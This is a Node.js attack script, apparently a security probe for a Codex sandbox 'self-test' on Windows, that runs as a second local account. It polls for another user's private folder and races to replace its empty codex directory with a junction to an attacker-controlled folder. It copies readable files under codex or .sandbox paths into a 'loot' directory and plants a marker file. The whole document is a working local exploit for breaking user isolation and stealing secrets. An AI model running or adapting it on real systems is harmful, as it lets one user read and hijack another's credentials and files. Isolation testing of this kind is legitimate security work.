// HACK-WIN7 (probe branch only, never landed): runs as the SECOND standard account (e2euser2). Polls a folder for the self-test's private folder and tries to list, read (length only), copy
// and plant in it. Never prints a file's content. usage: node h7racer.mjs <root> <outFile> <durationMs> <intervalMs> <lootDir> <tag>
import fs from "node:fs"; import path from "node:path";
const [, , root, outFile, durMs, intMs, loot, tag] = process.argv; const D = Number(durMs), I = Number(intMs); fs.mkdirSync(loot, { recursive: true });
const code = (e) => (e && e.code) || String(e).slice(0, 60);
const out = { tag, root, who: process.env.USERNAME || null, intervalMs: I, durationMs: D, startedAt: Date.now(), polls: 0, rootListErrors: {}, seen: {}, secretBytesCopied: 0, readableFiles: [], deniedCounts: {}, swapAttempts: [], plantResults: [] };
const bump = (k) => { out.deniedCounts[k] = (out.deniedCounts[k] || 0) + 1; };
const seenWalk = new Set();
function walk(dir, depth, base, rec) {
  let ls; try { ls = fs.readdirSync(dir, { withFileTypes: true }); rec.listed++; } catch (e) { bump("list:" + code(e)); rec.listDenied.push(path.relative(base, dir) || "."); return; }
  for (const e of ls) {
    const f = path.join(dir, e.name); const rel = path.relative(base, f);
    if (e.isDirectory() && !e.isSymbolicLink()) { if (depth < 6) walk(f, depth + 1, base, rec); continue; }
    try { const b = fs.readFileSync(f); rec.readable.push({ rel, bytes: b.length }); if (/codex[\\/]/.test(rel) || /\.sandbox/.test(rel)) { out.secretBytesCopied += b.length; try { fs.writeFileSync(path.join(loot, tag + "-" + rec.n++ + "-" + e.name), b); } catch { /* */ } } } catch (er) { bump("read:" + code(er)); rec.readDenied.push(rel); }
  }
}
const end = Date.now() + D; const slp = (ms) => new Promise((r) => setTimeout(r, ms));
while (Date.now() < end) {
  out.polls++; let names = null; try { names = fs.readdirSync(root); } catch (e) { out.rootListErrors[code(e)] = (out.rootListErrors[code(e)] || 0) + 1; }
  if (names) for (const n of names) if (n.startsWith("gilb-codex-selftest-")) {
    const base = path.join(root, n); const first = !out.seen[n]; if (first) out.seen[n] = { firstSeenMs: Date.now() - out.startedAt, walks: 0, lastWalk: null };
    if (first) { // the junction swap: replace the (still empty) private Codex home name with a link to the attacker's folder, before the bridge locks it
      const cd = path.join(base, "codex"); const lootDir = path.join(loot, "swapped-" + n);
      try { fs.mkdirSync(lootDir, { recursive: true }); } catch { /* */ }
      let r1 = "not tried"; try { fs.rmdirSync(cd); r1 = "removed the empty folder"; } catch (e) { r1 = "rmdir " + code(e); }
      let r2 = "not tried"; if (r1 === "removed the empty folder" || r1 === "rmdir ENOENT") { try { fs.symlinkSync(lootDir, cd, "junction"); r2 = "junction made"; } catch (e) { r2 = "junction " + code(e); } }
      out.swapAttempts.push({ base: n, afterMs: Date.now() - out.startedAt, rmdir: r1, junction: r2 });
    }
    if (out.seen[n].walks < 40) { const rec = { listed: 0, readable: [], readDenied: [], listDenied: [], n: 0 }; walk(base, 0, base, rec); out.seen[n].walks++; out.seen[n].lastWalk = { listed: rec.listed, readableCount: rec.readable.length, readDeniedCount: rec.readDenied.length, listDenied: rec.listDenied.slice(0, 10), readable: rec.readable.slice(0, 40), readDenied: rec.readDenied.slice(0, 40) };
      for (const r of rec.readable) if (!out.readableFiles.some((x) => x.n === n && x.rel === r.rel)) out.readableFiles.push({ n, ...r, atMs: Date.now() - out.startedAt });
      try { fs.writeFileSync(path.join(base, "codex", "h7-plant-by-e2euser2.txt"), "PLANT"); out.plantResults.push({ n, ok: true }); } catch (e) { if (!out.plantResults.some((x) => x.n === n)) out.plantResults.push({ n, ok: false, code: code(e) }); } }
  }
  if (out.polls % 40 === 0) fs.writeFileSync(outFile, JSON.stringify(out));
  await slp(I);
}
out.endedAt = Date.now(); out.readableUnderCodexOrSandbox = out.readableFiles.filter((x) => /codex[\\/]/.test(x.rel)).length; out.lootFiles = (() => { try { return fs.readdirSync(loot).length; } catch { return null; } })();
fs.writeFileSync(outFile, JSON.stringify(out)); console.log("RACER DONE " + tag + " polls=" + out.polls + " seen=" + Object.keys(out.seen).length + " readableUnderCodex=" + out.readableUnderCodexOrSandbox);
